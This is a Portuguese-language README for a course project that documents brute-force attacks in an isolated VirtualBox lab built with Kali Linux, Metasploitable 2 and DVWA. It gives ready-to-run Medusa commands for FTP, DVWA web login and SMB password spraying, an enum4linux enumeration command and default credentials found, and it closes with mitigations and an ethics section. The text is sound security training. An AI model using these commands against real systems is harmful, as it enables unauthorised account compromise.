# 🔐 Desafio DIO — Ataques de Força Bruta com Medusa, Kali Linux e Metasploitable 2

Este projeto demonstra a implementação de ataques de força bruta utilizando o Kali Linux, a ferramenta **Medusa** e ambientes vulneráveis como **Metasploitable 2** e **DVWA**.  
Todo o ambiente foi configurado em máquinas virtuais no VirtualBox usando rede **Host-Only**.

O objetivo é explorar vulnerabilidades de autenticação, documentar o processo e explicar mitigações.

---


# 🔎 1. Enumeração Inicial

Antes de realizar os ataques, executei um scan direcionado nos serviços que seriam utilizados nos testes (FTP, SSH, HTTP e SMB).
O comando utilizado e resultados obtidos foram:


![Nmap Scan](images/scan_nmap.png)


---
#  🐍  2. Criação de Wordlists

Realizado a criação das wordlists que serão utilizadas nos testes, os comandos utilizados foram:




![Create Wordlists](images/create_wordlists.png)

---
# 🐍 3. Teste 1 – Ataque de Força Bruta no FTP

Ataque baseado na tentativa de adivinhar usuário e senha do servidor FTP usando milhares de combinações até encontrar uma válida.

### Serviço alvo:

- **Porta:** FTP (21)
- **Usuário conhecido:** `msfadmin`

---

### 🔧 Comando utilizado

```bash
medusa -h 192.168.56.3 -u msfadmin -P ftp-wordlist.txt -M ftp
```
---

### 📸 Evidência do ataque:

**Senha encontrada:** 

![Ataque FTP](images/atkFTP.png)


---
# 🌐 4. Teste 2 – Ataque Web (DVWA – Login)

Esse ataque se refere a qualquer tentativa de explorar falhas em sites ou aplicações web — como SQL Injection, XSS, força bruta em logins, upload malicioso, etc.

## Acessando DVWA:
http://127.0.0.1/dvwa/login.php


## Comando usado no Medusa:

```bash
medusa -h 127.0.0.1\ 
-U users.txt \
-P common-passwords.txt \
-M http \ 
-m PAGE:'/dvwa/login.php/username=^USER^&password=^PASS^&Login=Login' \ 
-m 'FAIL=Login failed'\
-t 6

```

✔️ Resultado esperado:
ACCOUNT FOUND: [http] Host: 127.0.0.1 User: admin Password: password


![Ataque Brute Force](images/resultadoBruteForce.png)

---

# 📁 5. Teste 3 – Password Spraying em SMB

Ataque que realiza tentativas com senhas comuns (ex.: Password123, Admin123) contra vários usuários no serviço SMB, evitando bloqueios por tentativas excessivas.

## 🔸 5.1 Enumeração de usuários SMB

### Comando usado:

```bash
enum4linux -a 192.168.56.101 | tee smb_enum.txt
```


### Retorno do comando com os usuários conhecidos:

```bash
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none
```
___
## 5.2 Password Spraying (mesma senha para vários usuários)


### Código para o ataque:
```bash
medusa -h 192.168.56.3 -U smb_users.txt -P smb-spray.txt -M smbnt
```
### Resultado do ataque:

![Ataque Spraying em SMB](images/resultadoSmb.png)
___
# 🛡️ 6. Medidas de Mitigação

✔️ Reforço de Senhas

- Senhas longas (mínimo 12 caracteres)
- Misturar letras, símbolos e números
- Trocas periódicas

✔️ Proteções contra força bruta

- Fail2ban: bloqueia IPs após falhas repetidas.
- Bloqueio temporário: impede tentativas contínuas.
- Captchas: evitam ataques automatizados em formulários.
- MFA: mesmo com senha vazada, o invasor não acessa sem o segundo fator.

✔️ Hardening do sistema

- Desabilitar serviços fracos: substituir FTP por SFTP evita senhas expostas.
- Restringir SMB: evitar exposição à internet reduz superfície de ataque.
- Atualizações: corrigem vulnerabilidades conhecidas.

✔️ Monitoramento

- Logs centralizados: facilita detectar padrões de ataque.
- Alertas: avisa rapidamente sobre tentativas repetidas ou suspeitas.

___

# ⚖️ 7. Considerações Éticas e Limitações

### ✔️ Ambiente Controlado
Todos os testes foram realizados apenas em máquinas virtuais isoladas, com autorização total e sem risco para sistemas reais.

### ✔️ Finalidade Educacional
O objetivo deste projeto é exclusivamente didático, focado em aprender técnicas de segurança ofensiva e entender vulnerabilidades.

### ✔️ Conduta Ética
Ataques como força bruta, password spraying ou exploração web não devem ser executados em ambientes sem permissão, pois podem gerar danos, vazamento de dados e consequências legais.